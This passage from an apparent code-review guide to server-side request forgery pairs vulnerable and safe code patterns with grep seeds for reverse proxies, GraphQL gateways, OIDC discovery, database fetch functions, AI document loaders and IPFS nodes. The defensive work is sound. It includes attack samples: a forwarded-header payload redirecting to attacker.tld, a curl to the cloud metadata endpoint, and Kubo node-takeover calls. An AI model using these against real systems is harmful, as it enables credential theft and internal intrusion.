**Header-gating triage (reachability, like the IMDSv2 note below):** a GET-only SSRF that cannot set request headers reaches **none** of the header-gated endpoints — GCP (`Metadata-Flavor: Google`), Azure IMDS (`Metadata: true`), Azure App Service (`X-IDENTITY-HEADER`), or AWS IMDSv2 (token header). Worse for the attacker, any path that *adds* `X-Forwarded-For` — which most reverse proxies do — is **rejected outright by GCP and Azure IMDS**. And the ECS/EKS/Lambda credential targets are built from per-task/per-pod env vars (`AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` / `_FULL_URI`) or are env vars themselves, so they need that value, not just link-local reach. For a header-incapable or `X-Forwarded-For`-injecting SSRF, do not claim credential theft through these endpoints — note this in triage, as for IMDSv2; the finding is rated by what the request does reach, and this is no Severity Downgrade Rule trigger. Cross-ref `kubernetes_cloud_security.md`.

## URL-Fetch / Media-Proxy SSRF (`url=` parameter pattern)

A very common SSRF shape is an endpoint that accepts a full URL (or host) in a request parameter and fetches it server-side as a "convenience" feature. This is a **class**, not a single product — detect it by the *fetch-by-user-URL* shape regardless of framework or language.

**Source parameter names to flag** (when the value is, or becomes, an absolute URL/host passed to an outbound client): `url`, `src`, `source`, `image`, `imageUrl`, `img`, `target`, `dest`, `uri`, `link`, `feed`, `callback`, `webhook`, `to`, `proxy`, `fetch`, `load`, `remote`.

**Feature archetypes — all the same class:**
- Image optimizers / resizers / thumbnailers (`/image?url=`, `/cdn-cgi/image/`, imgproxy, thumbor, Cloudinary `fetch`); **image-dimension probes that fetch a URL** — Node `probe-image-size(url)`, `image-size` on a remote URL — are also SSRF sinks
- Link preview / URL unfurling / oEmbed / favicon fetchers — the ubiquitous "paste a URL, we show a preview" feature fetches the user URL server-side. **Named Node libraries to grep** (each takes a user URL and fetches it): `open-graph-scraper`, `link-preview-js`, `unfurl.js`, `metascraper`, `link-preview-generator`, `node-oembed`/`oembed`, `metadata-scraper`, `@extractus/article-extractor`, and **feed readers** `rss-parser` (`parser.parseURL(url)`) — the Node analog of Python `feedparser` / Go `gofeed`. Same class in any language; these are just the common Node names. Common **Python** equivalents that fetch the URL the same way: `micawber`/`python-oembed` (oEmbed), `linkpreview`, `python-opengraph`/`opengraph`, `newspaper`/`trafilatura` (article extractors). **Ruby**: `MetaInspector.new(url)`, `Mechanize#get`, `opengraph`/`oembed` gems
- **Server-side DOM / scraping that fetches subresources** — Node `jsdom` `new JSDOM(html, { resources: 'usable' })` fetches every `<img>`/`<script>`/`<link>`/`<iframe>` in attacker-supplied HTML (and `runScripts: 'dangerously'` executes them → SSRF **and** RCE); `happy-dom` with resource loading enabled behaves the same. Cheerio itself does not fetch, but a scrape-then-fetch of discovered links is the same sink one hop later
- PDF / screenshot / HTML-to-image renderers (a headless browser fetches the URL)
- "Import from URL" / avatar-from-URL / remote file import
- Outbound webhooks / health-check pingers where the caller sets the URL

**Concrete instance — Next.js Image Optimization (`/_next/image?url=...`)**: the optimizer fetches `url` server-side; the host allowlist lives in `next.config.js`.
```js
// VULN — wildcard host allowlist lets the optimizer fetch ANY host (SSRF)
images: { remotePatterns: [{ protocol: 'https', hostname: '**' }] }   // or hostname: '*'
images: { domains: ['*'] }                                            // legacy field, same problem
// VULN — broad subdomain wildcard: pivot to internal via an open redirect on ANY matching subdomain
images: { remotePatterns: [{ hostname: '*.example.com' }] }
// SAFE — explicit, non-wildcard hosts only
images: { remotePatterns: [{ protocol: 'https', hostname: 'cdn.example.com' }] }
```
- **VULN**: `dangerouslyAllowSVG: true` (or any image proxy that serves the fetched SVG inline) — attacker points `url=` at a malicious SVG and gets stored/reflected XSS in the app origin. SVG is active content; see `xss.md`.

**What to flag**: any archetype above where the destination host is user-controlled and there is NO explicit non-wildcard host allowlist, NO scheme restriction to `http(s)`, and NO block of internal ranges / metadata IPs. The "resize / preview / import" feature is not a mitigation — it **is** the sink.

**FALSE POSITIVE**: destination restricted to an explicit non-wildcard host allowlist; user value confined to a path segment under a hardcoded base; `url=` only ever resolves to a fixed first-party asset host with validation.

### Webhook Test / Verify URL Features

Integration UIs often expose **test**, **ping**, **verify**, or **validate** actions that POST/GET a user-supplied callback URL server-side — same SSRF class as `url=` proxies with higher trust (may run from job workers with cloud credentials). See `webhook_integration_security.md` for CRUD IDOR, inbound signature gaps, and naming patterns (`testWebhook`, `pingWebhook`, `verifyUrl`, `sendTest`, `validateWebhook`).

**Grep seeds**: `testWebhook`, `pingWebhook`, `verifyUrl`, `sendTest`, `validateWebhook`, `checkEndpoint`, `webhook.*test`, `callback.*verify`.

## SSRF via Host / Forwarded Headers (request-context-derived URLs)

Servers sometimes build an *internal* request URL from request-context headers the client controls — `Host`, `X-Forwarded-Host`, `X-Forwarded-Proto`, `X-Forwarded-Server`, `Referer`, `Origin`. Because these are attacker-controllable, the "internal" fetch (or generated absolute link/callback) can be redirected to an arbitrary host. Framework-agnostic class; also drives password-reset link poisoning and cache poisoning.

**VULN shape**: `fetch(`${req.headers['x-forwarded-host']}/internal/path`)`; `new URL(path, `https://${req.headers.host}`)` then fetched; building absolute callback/reset URLs from `Host`.

### Origin assembled by template-literal — earliest-interpolated header rewrites the whole URL

A common adapter/framework idiom builds the request origin by string-interpolating several request-derived values into one URL: `url = new URL(`${proto}://${host}${port}${req.url}`)` where `proto` ← `X-Forwarded-Proto`, `host` ← `Host`/`X-Forwarded-Host`, `port` ← `X-Forwarded-Port`. Validating **only** the host (the typical fix / the typical first CVE) is insufficient: whichever attacker-controlled value is interpolated **earliest** can absorb the rest of the template. Injecting a full URL plus a trailing `?` into the **scheme** slot relocates the real host/path into a harmless query string and rewrites scheme+host+port+path entirely:

```
X-Forwarded-Proto: https://attacker.tld/x?ignored=
# → new URL("https://attacker.tld/x?ignored=://realhost/realpath")  → origin = attacker.tld
```

Because the resulting `URL` object then feeds (a) server-side `fetch`/API calls → **SSRF**, (b) absolute links / `Location` → **open redirect** (`open_redirect.md`), and (c) cached responses → **cache poisoning / SXSS** (`web_cache_deception.md`), this single construction is the shared root cause of all three. **SAST signal**: any URL/origin built by interpolating `X-Forwarded-Proto`/`-Port`/`-Host`/`Host` into a template literal (or concatenation) where **every** interpolated segment is not independently validated — not just the host. Same caveat for an `ORIGIN`/`PUBLIC_URL`-style env var that, when unset, silently falls back to these headers. **SAFE**: build the origin from server config only; if forwarded headers are required, validate scheme against `{http,https}`, port against a numeric allowlist, and host against a domain allowlist — each one — before assembly.

### Whole inbound request reused in an outbound fetch (header/body smuggling + crash DoS)

When a server forwards the **entire incoming request** (method, headers, and body) into an outbound `fetch`/client — common in proxy/reroute/data-loader code paths — two issues compound the SSRF: (1) request headers/body are smuggled to the (attacker-influenced) target, and (2) a forbidden/malformed header per the Fetch spec (`Transfer-Encoding`, a body without `Content-Length`, etc.) makes the outbound call **throw**, and if that fetch is not wrapped in try/catch the error propagates and **crashes the process → one-shot DoS** (`denial_of_service.md`). **SAST signal**: an outbound client call constructed from `req.headers`/`req.body` wholesale, especially without a surrounding try/catch. **SAFE**: forward only an explicit allowlist of headers, never the raw body to an unvalidated host, and wrap outbound fetches so a network/validation error cannot crash the worker.

### Referer (and Other Headers) as Outbound Fetch Source

**VULN condition**: background jobs, analytics, link preview, or "fetch URL from header" helpers pass `Referer`, `Origin`, `X-Forwarded-For`-derived URLs, or stored header values directly to outbound HTTP clients — not just Host-derived absolute URL construction.

```javascript
// VULN: Referer header becomes SSRF sink
const ref = req.headers.referer || req.headers.referrer;
await axios.get(ref);  // attacker sets Referer: http://169.254.169.254/
```

```python
# VULN: webhook/ping uses Referer or callback header without allowlist
requests.get(request.headers.get('Referer'))
```

**Grep seeds**: `referer`, `referrer`, `headers\[.Referer`, `getHeader\(.Referer`, `req\.headers\.referer` adjacent to `fetch|requests\.|HttpClient|axios|curl`.

**SAFE**: never fetch raw header URLs; if required, parse and allowlist hostname same as explicit `url=` parameters.

**Concrete instance — Next.js Server Actions** (`"use server"` functions dispatched via the `Next-Action` header): older versions built the internal subrequest URL from the request `Host` header, so a spoofed `Host` turned action dispatch into blind→full-read SSRF (the `Next-Action` token selects the function; the request path is ignored). Generic lesson: any server-side request whose **authority** is derived from a request header is SSRF unless the host is validated against an allowlist.

**SAFE**: derive the base URL from server config/environment (e.g. `process.env.PUBLIC_URL`), not from request headers; validate `Host`/`X-Forwarded-Host` against an allowlist before use.

**Concrete instance — Next.js Middleware header pass-through (`NextResponse.next({ headers })`, CVE-2025-57822)**: `middleware.{ts,js}` is widely assumed to make *no* outbound request ("it just forwards headers"), so this SSRF is routinely missed — do **not** treat a middleware that only enriches/forwards headers as sink-free. When middleware puts the **inbound, client-controlled request headers** into the **top-level `headers` init** of `NextResponse.next()` / `NextResponse.rewrite()`, those become *middleware/response* headers that Next.js's routing pipeline re-parses; a client-supplied **`Location`** header in that set makes the origin server issue an **internal subrequest to the attacker's URL** → SSRF into internal infra (self-hosted; `next < 14.2.32`, or `15.x < 15.4.7`). The outbound request is issued by the **framework**, not by any `fetch()` in app code — which is why per-file sink scanning misses it. The safe API shape is nearly identical, so the bug is the **placement** of the headers, not their presence:

```js
// VULN — client headers in the TOP-LEVEL `headers` init: a client `Location:`
//        header is re-interpreted by the router and fetched server-side (SSRF)
return NextResponse.next({ headers: request.headers });
const h = new Headers(request.headers); h.set("x-tenant", t);
return NextResponse.next({ headers: h });        // same bug — the clone still carries the client `Location`
// SAFE — pass request context via the NESTED `request.headers` init, not top-level `headers`
return NextResponse.next({ request: { headers: h } });
```

**SAST signal**: in `middleware.{ts,js}`, any `NextResponse.next(`/`NextResponse.rewrite(` whose `init` sets a **top-level `headers`** derived from `request.headers`/`req.headers` (directly or via `new Headers(request.headers)`). The nested `{ request: { headers } }` form is the fix, not the bug. **Grep seeds**: `NextResponse\.(next|rewrite)\(\s*\{[^}]*\bheaders\b` in `middleware.*`, then confirm the headers value comes from the inbound request. **SAFE**: build the forwarded set via `{ request: { headers } }`, and never propagate response-controlling headers (`Location`, `Refresh`) from the client.

### Overly-permissive reverse proxy (Host-routed upstream)

A reverse proxy whose **upstream is derived from the request** turns the proxy itself into an SSRF primitive — the attacker sets the `Host` header (or a path/variable the proxy interpolates) and the proxy forwards to an internal target.

```nginx
# VULN: upstream built from the client-controlled Host header
location / {
    proxy_pass http://$http_host;          # attacker: Host: 169.254.169.254
}
# VULN: upstream taken from a request variable / path segment
location /proxy/ {
    proxy_pass http://$arg_target;          # ?target=169.254.169.254
}
```

```bash
# Equivalent at the wire level: open proxy routes by Host header
curl http://target/latest/meta-data/ -H "Host: 169.254.169.254"
```

**VULN condition**: `proxy_pass`/`ProxyPass`/upstream address contains a variable fed by `$http_host`, `$host`, `$arg_*`, `$request_uri`, or a user path segment with no allowlist — equivalently a Caddy `reverse_proxy`/dynamic-upstream dial address built from a request placeholder (`{http.request.host}`, `{http.request.header.*}`, `{query.*}`, `{path.*}`), or any proxy whose upstream is interpolated from the inbound request. **SAFE**: hardcode upstreams (or map through a fixed allowlist), and set the upstream `Host` from config, not the inbound header. Cross-ref `nginx_security.md`, `reverse_proxy_access_bypass.md`, `host_header_poisoning.md`.

**Apache `ProxyPass` without a trailing slash → upstream-authority injection.** When the `ProxyPass` source and target are not both slash-terminated, Apache appends the client path to a bare origin, letting the client smuggle an authority into the upstream URL — a fixed (non-variable) upstream is still vulnerable:

```apache
# VULN — no trailing slash: GET /@evil.com/ → upstream http://backend@evil.com/  (also /.evil.com/)
ProxyPass        / http://backend
ProxyPassReverse / http://backend

# SAFE — slash-terminate both sides so the path is appended under the pinned host
ProxyPass        / http://backend/
ProxyPassReverse / http://backend/
```

Recon: `ProxyPass`/`ProxyPassMatch` whose source or target lacks a trailing `/`; reject `@` and leading-dot first path segments at the edge. Cross-ref `reverse_proxy_access_bypass.md`.

**Recognized sanitizers summary**: hostname-sanitizing prefixes, allowlist/`contains` guards, host equality checks, regexp barriers, fixed-prefix string construction (Python partial), `encodeURIComponent` (JS), redirect-check helpers (Go), `AntiSSRF` validators (Python), models-as-data `request-forgery` barriers.

## GraphQL Resolver SSRF

GraphQL **resolver arguments** are remote user input. Resolvers that fetch remote resources — webhooks, import-from-URL, avatar/image proxy, link preview — pass `args` fields directly into outbound HTTP clients. The same SSRF class applies when the destination is a **single URL string** or **decomposed components** (`scheme`, `host`, `port`, `path` / `baseUrl` + `path`) assembled server-side.

**Field/arg name heuristics** (when value reaches a fetch sink): `url`, `importUrl`, `fetchUrl`, `download`, `remote_url`, `target_url`, `webhook`, `callback`, `imageUrl`, `source`, `link`, `endpoint`.

**Vulnerable conditions**:
- Resolver builds `fetch(args.url)` / `requests.get(args.importUrl)` with no host allowlist
- Decomposed args: `f"{args.scheme}://{args.host}:{args.port}{args.path}"` then `axios.get(...)` — attacker sets `host` to `169.254.169.254` or `metadata.google.internal`
- Stored URL on a GraphQL type resolved later without write-time or read-time allowlist validation

**Grep seeds** — resolver signature → outbound client:
```bash
rg -n "async\s+\w+\(|def\s+\w+\(|func\s+\(.*\)\s*\(|resolve\s*\(" --glob '*.{js,ts,py,go,java,rb,cs}' -A12 | rg -n "importUrl|fetchUrl|remote_url|target_url|download|webhook|callback|imageUrl"
rg -n "(importUrl|fetchUrl|remote_url|target_url|args\.(url|host|scheme|port|path))" --glob '*.{js,ts,py,go,java}' -A3 | rg -n "fetch\(|requests\.(get|post)|axios\.|http\.Get|HttpClient|urllib|httpx|aiohttp"
rg -n "scheme.*host|host.*port.*path|baseUrl.*path" --glob '*.{js,ts,py,go}' -B2 -A4 | rg -n "fetch|requests|axios|http\.Get"
```

**VULN**:
```python
def resolve_import_url(parent, info, url):
    return requests.get(url).text  # args.url fully attacker-controlled

def resolve_fetch(parent, info, scheme, host, port, path):
    return httpx.get(f"{scheme}://{host}:{port}{path}").json()  # decomposed SSRF
```

**SAFE**: same as general SSRF — strict hostname allowlist, resolve-then-validate IP with pinning, scheme restricted to `https`, user input never as authority; apply at resolver boundary before any outbound call. Cross-ref `graphql_injection.md` (resolver-layer injection vs document injection).

### GraphQL gateway / data-source frameworks (declarative upstream URL construction)

Beyond hand-written resolvers and code-level clients (Apollo `RESTDataSource` etc., above), **GraphQL gateways / BFFs / "virtual graph" frameworks build the upstream URL declaratively** — from config, a directive, or a URL template — and then fetch it for you. The same base-rebasing / authority-injection SSRF applies, but the sink is a config string or template rather than a `fetch(` call, so a resolver-only or grep-for-`fetch` scan misses it. Three shapes to flag:

1. **Admin/metadata-settable upstream URL reachable via a privileged op.** Frameworks that register upstreams at runtime (remote schemas, action handlers, data sources) take a full URL from a metadata/admin API. If that API is reachable (exposed metadata endpoint, weak/forwarded admin role, a `create_*`/`add_*` permission granted too broadly), an attacker points the upstream at `http://169.254.169.254/…` or an internal service → SSRF. Real example: **Hasura `add_remote_schema` remote-schema URL injection, CVE-2021-47715 (CWE-918)**; equivalently a Hasura **action handler** set to an IMDS URL, or a WunderGraph/Mesh data-source `url` taken from a settable source.
2. **URL template interpolating field arguments / session / headers into host or path.** Gateways let you template the upstream URL with placeholders — Tyk UDG / WunderGraph `:id` and `{{.arguments.x}}` / `{{.object.id}}`, StepZen `@rest(endpoint: "…$args…")`, Hasura REST-connector `{{$base_url}}/{{…}}`, GraphQL Mesh / `@omnigraph` operation paths, **AWS AppSync HTTP resolvers** (`resourcePath: \`/v1/users/${ctx.args.id}\`` / VTL `"resourcePath": $util.toJson("/.../$ctx.args.x")` joined to the data-source endpoint), **Apollo Connectors** `@connect(http: { GET: "…{$args.id}…" })` (and — when no `@source(baseURL:)` is set — the `URLPathTemplate` is a **full URL**, so an `$args`-derived value in host position is direct SSRF), and **Dgraph** `@custom(http: { url: "https://api/$id", … })` / `@lambda`. If a user-controlled value lands in the **authority** (host) position, or in the **first path segment** of a base-relative resolve, or is not URL-encoded (Hasura explicitly requires `escapeUri()`; AppSync `$util.toJson`/`$util.urlEncode` on templated values), the attacker rebases the request: host injection, `@`-userinfo confusion (`{{base}}@evil.com`), absolute/`//` override, or extra-segment SSPP (`../`, `?`, `#`). Severity by placeholder position: a placeholder that **occupies, or can break out to, the host/authority or scheme** (e.g. `http://{{.arguments.host}}/...`, or a first-segment value that rebases the URL) is **high-severity SSRF (CWE-918)**; a placeholder confined to a *later* path segment under a fixed literal scheme+host is lower risk but still flag it if the value is not URL-encoded/allowlisted (extra-segment SSPP via `@`, `/`, `?`, `#`, `../`).
3. **Header/credential forwarding to a user-influenced upstream.** Gateways that forward the client `Authorization`/cookies to the upstream (WunderGraph header forwarding, Hasura remote-schema header pass-through, Apollo Connectors `headers: [{ name, value: "{$request.headers.authorization}" }]` / `from:`, Dgraph `forwardHeaders`/`secretHeaders`) leak those credentials to whatever host shape 1/2 selects — same credential-leak impact as axios CVE-2025-27152.

Lower-priority but same class (remote-schema/stitching executors built from a config/input URL): GraphQL-Tools / Yoga `buildHTTPExecutor({ endpoint })` / `url-loader` (`loadSchema(url)`), Hot Chocolate (.NET) `AddRemoteSchema`/HTTP stitching, Grafbase connectors `url`, and Apollo Router / Cosmo **subgraph URL override / coprocessor** when the subgraph routing URL is dynamic — flag when the endpoint is non-literal or runtime-settable.

**SAST signals**:
- Config/metadata field naming an upstream: `add_remote_schema`/`remote_schema`, action `handler`, datasource `url`/`baseURL`/`base_uri`, `@rest(endpoint:`, Mesh `baseUrl`/`@omnigraph` source, AppSync `resourcePath`, Apollo Connectors `@connect`/`@source`/`URLPathTemplate`, Dgraph `@custom(http:`/`@lambda`, stitching `buildHTTPExecutor`/`loadSchema`/`AddRemoteSchema` — whose value is **non-literal** (env-or-input-derived) or settable via a metadata/admin route, especially if that route's authz is weak/forwarded.
- URL templates with placeholders (`{{.arguments`, `{{.object`, `{{$body`, `{{$session_variables`, `:param`, `$args`, `{$args.`, `$ctx.args`/`ctx.args` in `resourcePath`, `$id`/`$<argName>` in a Dgraph `@custom` `url`) where the placeholder can occupy host/scheme/first-segment, or templated values are interpolated **without** an encode/allowlist (e.g. missing `escapeUri`/`$util.urlEncode`).
- Upstream header forwarding (`forwardClientHeaders`, `forward_client_headers`, `forwardHeaders`, `secretHeaders`, `{$request.headers`, pass-through `Authorization`) combined with any of the above.

**SAFE**: treat upstream URLs as deploy-time config from a trusted source (env/secret), not runtime/admin-settable by untrusted roles; lock down metadata/admin endpoints and `create_*`/`add_*` permissions (default-deny). For templates, keep the scheme+host **fixed and literal**, only allow placeholders in later path/query positions, URL-encode every interpolated value (`escapeUri` or equivalent), and reject values containing `@ : / \ ? #` or that parse as absolute/`//`. Re-validate the resolved host against an allowlist before fetch; do not forward client credentials to non-allowlisted hosts. Cross-ref `graphql_injection.md` (Request Forgery / resolver-layer SSRF), `server_side_request_forgery` host-allowlist + IP-pinning patterns above, and `api_security.md` (server-side parameter pollution).

## Identity-Provider URL Fetch (OIDC / OAuth / SAML — discovery, JWKS, metadata, `request_uri`)

A federated-login backend **fetches URLs that the identity provider (or a tenant admin) supplies**, and those URLs are attacker-influenceable whenever an attacker can register/configure an IdP, run a "test connection / discover" action, or control the issuer a token claims. The fetch is server-to-server with no user in the loop, so it is classic SSRF — but it hides behind auth-library calls (`Issuer.discover`, `jwksClient`, SAML metadata parse), so a grep-for-`fetch` scan misses it. This is a very common, high-impact surface (IMDS theft, internal port scan, key substitution).

**Attacker-controlled URL sources to flag** (each is fetched server-side):
- **OIDC discovery**: `<issuer>/.well-known/openid-configuration` where the issuer/discovery URL comes from tenant config, a "run discovery" admin action, or (worst) the `iss` claim of an unverified token. Real: **Amazon Cognito "Run discovery"** allowed `localhost`/IMDS issuers; **sigstore/fulcio** followed cross-host redirects from discovery (blind SSRF + JWKS substitution + k8s SA-token leak, GHSA-f5mr-q85p-6hh6).
- **`jwks_uri` / `token_endpoint` / `userinfo_endpoint` / `registration_endpoint`** read **out of the discovery document** and then fetched — a malicious discovery doc points these at `http://127.0.0.1:…` / `http://169.254.169.254/…`.
- **OIDC `request_uri`** (pushed/by-reference request objects) and **OAuth `logo_uri`/`jwks_uri`/`sector_identifier_uri`** in dynamic client registration — server dereferences a client-supplied URL. Also **`backchannel_logout_uri`** (RP-registered): the OP sends a **server-side POST** (a logout token) to it at logout, so a registrant-controlled `backchannel_logout_uri` pointed at `http://169.254.169.254/…` / an internal host is SSRF fired later by the logout flow (grep-for-`fetch` misses it — the call lives in the OP's logout handler). `sector_identifier_uri` is additionally fetched to read a JSON **array of `redirect_uris`**, so its *contents* are trusted too — validate the host before fetch and the parsed values after.
- **SAML metadata URL** (IdP/SP metadata fetched by URL) and **`AssertionConsumerServiceURL`**-style callback fetches.

**SAST signals**:
- Auth-library discovery/JWKS calls whose URL/issuer argument is **non-literal**: `Issuer.discover(`, `discoverProviderMetadata(`, `openid-configuration`, `jwksClient({ jwksUri:`, `jwks_uri`, `get_signing_key`, `PyJWKClient(`, `WellKnownOpenidConfiguration`, `MetadataAddress =` (.NET OIDC), `python3-saml`/`OneLogin` metadata-by-URL, `samlMetadataUrl`.
- The URL/issuer traces from tenant/admin config, a `test`/`discover`/`verify` endpoint, or an unverified token claim (`iss`, `request_uri`).
- Token attached **globally** by the HTTP transport (so it leaks on cross-host redirect / to the `jwks_uri` host) — see CVE-2025-27152 credential-leak pattern.

**VULN**:
```javascript
// issuer comes from tenant config / "run discovery" / token iss — fully attacker-influenceable
const issuer = await Issuer.discover(tenant.issuerUrl);            // fetches /.well-known/openid-configuration
const jwks   = jwksClient({ jwksUri: issuer.metadata.jwks_uri });  // jwks_uri read from a malicious discovery doc
// redirects followed by default + Authorization attached globally => blind SSRF + credential/IMDS leak
```

**SAFE**: allowlist issuer hosts (exact host match, not `startsWith`/suffix); require `https`; resolve-then-validate IP and **pin the connection** to the validated IP (kills the validate-then-fetch DNS-rebinding/TOCTOU window — see *DNS Rebinding* patterns above); **disable redirects** on discovery/JWKS clients or re-validate every hop against the same host; cap response size/time; attach the IdP token/credential **only** when the outgoing host exactly matches the configured issuer host (never globally). Cross-ref `authentication_jwt.md`; see the IP-pinning / DNS-rebinding patterns above.

## Database-Layer SSRF (federated / remote-fetch functions & engines)

The outbound request is made by **the database**, not the app's HTTP client — so the sink is a SQL string, not `requests.get(`. Reached either directly (an exposed query interface / admin console) or, more commonly, **as a second-stage payload of SQL injection** (see `sql_injection.md`). Flag user-controlled host/URL reaching any of these remote-fetch primitives; severity is high because the DB host often sits deep in the network with IMDS/admin reachability.

| Engine | Remote-fetch primitive (SSRF/XSPA sink) |
|--------|------------------------------------------|
| PostgreSQL | `dblink('host=… port=…', …)` / `dblink_connect`, `postgres_fdw` server `host`/`port`, `COPY … FROM PROGRAM 'curl …'`, extensions `http`/`pgsql-http` (`http_get(url)`) |
| MySQL/MariaDB | `FEDERATED` engine `CONNECTION='mysql://user@host:port/…'`, `LOAD DATA [LOCAL] INFILE`/`LOAD_FILE` to UNC, HTTP UDFs |
| MSSQL | `OPENROWSET`/`OPENDATASOURCE` (provider connection string), linked servers (`sp_addlinkedserver`), `xp_dirtree`/`xp_fileexist` to UNC (NTLM-relay/port-probe), `SQLHttp` CLR |
| Oracle | `UTL_HTTP.request`, `UTL_TCP`, `HTTPURITYPE(url).getclob()`, `DBMS_LDAP.init`, `UTL_SMTP`, `DBMS_SCHEDULER` external jobs |
| ClickHouse | `url('http://…', format)` table function, `postgresql(host:port,…)`/`mysql(…)`/`mongodb(…)` table functions, `URL`/`PostgreSQL` table engines, `url_base` relative-resolve |
| DuckDB / analytics | `httpfs` `read_csv('http://…')`/`read_parquet('s3://…')`, `INSTALL`/`LOAD` from URL; Spark/Presto/Trino external tables & connector URLs |
| MongoDB | `$out`/`$merge` to a connection string, `$lookup` against a configured remote |

**SAST signals**: any of the above primitives whose host/URL/connection-string argument is **non-literal** (built from a parameter, request field, or concatenated SQL); `FROM PROGRAM`, `OPENROWSET(`, `UTL_HTTP`, `dblink(`, `CONNECTION='`, `http_get(`, `url(` in a query builder string; user input flowing into a connection DSN. Also treat as the impact-amplifier of any SQLi finding.

**SAFE**: don't expose these primitives to app-tier roles (revoke `dblink`/`http`/`FEDERATED`/`UTL_HTTP` execute; least-privilege DB account — see `sql_injection.md`); never build connection strings/URLs from user input; if federation is required, pin remote hosts to a deploy-time allowlist and run the DB with egress firewalling so it cannot reach IMDS/localhost/RFC1918.

## LLM / RAG Document Loaders & Agent "Fetch URL" Tools

Modern AI features fetch URLs server-side: RAG **document loaders** ingest a user-supplied URL, web-crawler loaders **recursively follow links found in fetched pages** (so the taint source is *page content*, not just the initial arg), multimodal token-counting/vision paths fetch `image_url`, and **agent tools** ("browse", "fetch", "http_request") let the model hit arbitrary URLs from a prompt. All are SSRF sinks; several shipped real CVEs.

**Affected/known patterns to flag**:
- **LangChain** — `RecursiveUrlLoader` `preventOutside` used `startsWith` (subdomain/prefix bypass) + no private-IP block (CVE-2026-26019 / GHSA-gf3v-fwqg-4vh7); `WebBaseLoader`, `AsyncHtmlLoader`, `UnstructuredURLLoader`, `SeleniumURLLoader`; `image_url` token counting `_url_to_size()` → `httpx.get` with validate-then-fetch DNS-rebinding (GHSA-r7w7-9xr2-qq2r, GHSA-2g6r-c272-w58r); `RequestsGetTool`/`requests` toolkit.
- **LlamaIndex** — `SimpleWebPageReader`, `BeautifulSoupWebReader`, `download_loader(...)`, `TrafilaturaWebReader`.
- **Generic** — any agent/tool function (`fetch`, `browse`, `http_request`, `read_url`, `scrape`) whose URL arg is model/prompt-derived; multimodal `image_url`/`document_url` passed to a fetcher for size/preview.

**SAST signals**: loader/tool constructors and methods above with a **non-literal URL** that traces from request body, prompt, tool-call arguments, or *crawled page content*; origin checks done with `startsWith`/suffix instead of `new URL(x).origin === base.origin`; `validate…then httpx.get/fetch` with a **separate** DNS resolution (TOCTOU); redirects left enabled; no private-IP/metadata block.

**VULN**:
```python
# url (and every link discovered on the page) is fetched with no SSRF policy
loader = RecursiveUrlLoader(url=user_url)        # follows page links → reaches 169.254.169.254 / RFC1918
docs = loader.load()
```

**SAFE**: validate **every** outbound hop (initial URL *and* discovered links) with semantic origin comparison (`new URL(link).origin === new URL(base).origin`), not `startsWith`; block private/reserved/metadata ranges and non-`http(s)` schemes; resolve DNS once and **pin** the connection to the validated IP (no validate-then-fetch); disable redirects or re-validate each hop; expose an `allow_fetching_images=False`/allowlist switch for multimodal paths. LangChain ships `validate_safe_url` / `SSRFSafeSyncTransport` — prefer the library's SSRF-safe transport over a bare client.

## IPFS Gateway & Node RPC SSRF

Two IPFS surfaces matter for SSRF.

**Kubo / go-ipfs node RPC API — a high-impact localhost target.** A Kubo node exposes an admin RPC at `http://127.0.0.1:5001/api/v0/` (bound to `localhost` by default, unauthenticated unless `--api-auth` is set). Reaching it is node takeover, not a read. It is **POST-only** — a `GET` returns `405`, so a GET-only SSRF cannot drive it — and it has a CSRF `Origin` guard, but that guard only blocks a mismatched **browser** `Origin` (`403`); a server-side request that sends **no `Origin` header succeeds (`200`)**, so the guard does not stop a POST-capable SSRF. High-value calls: `config/replace` rewrites the node config (rebind the API to `0.0.0.0`, add peers) for persistent compromise; `add` / `pin/add` / `files/write` write and pin data; `name/publish` hijacks IPNS names; `shutdown` stops the node (DoS); `key/gen|import|rm` manage keypairs. `config/show` dumps the full node config but **scrubs the private key and remote-service secrets** (it still leaks PeerID, listen addresses, bootstrap peers, and datastore layout) — treat it as admin-config disclosure, not key theft. Treat `:5001` like an unauthenticated Docker socket or Redis on localhost.

**Gateway / `ipfs://` / `ipns://` as a fetch sink.** When an app retrieves content through an IPFS HTTP gateway (default read-only `:8080`) from user input, the SSRF depends on what is user-controlled:
- **User-controlled gateway host** (`fetch(userGateway + "/ipfs/" + cid)`) — ordinary host-level SSRF; allowlist the gateway host.
- **`/ipns/<name>` with a user-supplied DNSLink domain** — the gateway resolves `_dnslink.<domain>` from a DNS `TXT` record the attacker controls (pointing at an `/ipfs/` or `/ipns/` target), so a user-named IPNS domain steers what the server fetches (`/ipns/` is mutable / name-based).
- **`add` / import / pin-by-URL features** — `ipfs add <url>` and pinning-service "pin from source URL" fetch an arbitrary user URL server-side (a `url=`-class sink).
- **Not SSRF by itself:** a `/ipfs/<CID>` fetch to a **fixed** gateway is content-addressed — the CID pins the bytes and the host is fixed, so it cannot be steered to an internal host. Flag only when the gateway host, an `/ipns/` DNSLink name, or an import-from-URL path is user-controlled.

**Grep seeds**:
```bash
rg -n "127\.0\.0\.1:5001|localhost:5001|/api/v0/|/ipfs/|/ipns/|ipfs://|ipns://|dnslink|dweb\.link|ipfs\.io" --glob '*.{js,ts,py,go,rb,java,php,cs}'
```

**SAFE**: keep the node RPC `:5001` bound to localhost and set `--api-auth`; never let request input choose the gateway host or an IPNS/DNSLink name without an allowlist; fetch `/ipfs/<CID>` only from a fixed pinned gateway; treat any user-URL "add/pin" feature as an SSRF sink (allowlist + resolve-and-pin). Cross-ref `kubernetes_cloud_security.md`.

## DNS-only / resolve-only severity

`dns.lookup` / `socket.gethostbyname` / equivalent on a user-controlled host **is** an SSRF-class sink (recon / internal hostname→IP oracle). It is **not** the same impact as an HTTP(S) fetch to metadata or an internal admin panel.

| Observable code shape | Max severity |
|-----------------------|--------------|
| Resolve only; return IP / ok/fail to caller; **no** follow-on `requests`/`fetch`/`http.client`/`net.Dial` to an application service | **Low** |
| Resolve only; response never returns IP (timing/error oracle only) | **Informational** (aligns with skill Blind-SSRF downgrade when no side effect) |
| Resolve **then** HTTP(S)/TCP fetch, or hit cloud metadata / internal gadget | Class default **High** / **Critical** as appropriate |

**Do not** apply the skill severity table's bare "SSRF → High" to resolve-only findings. "Any DNS is High" is a false rationalization.

```python
# Low — DNS oracle only
host = urlparse(request.json["url"]).hostname
return {"ip": socket.gethostbyname(host)}

# High — fetch after resolve (or instead)
requests.get(request.json["url"], timeout=3)
```

## Blind SSRF — Internal Gadget / Impact Catalog

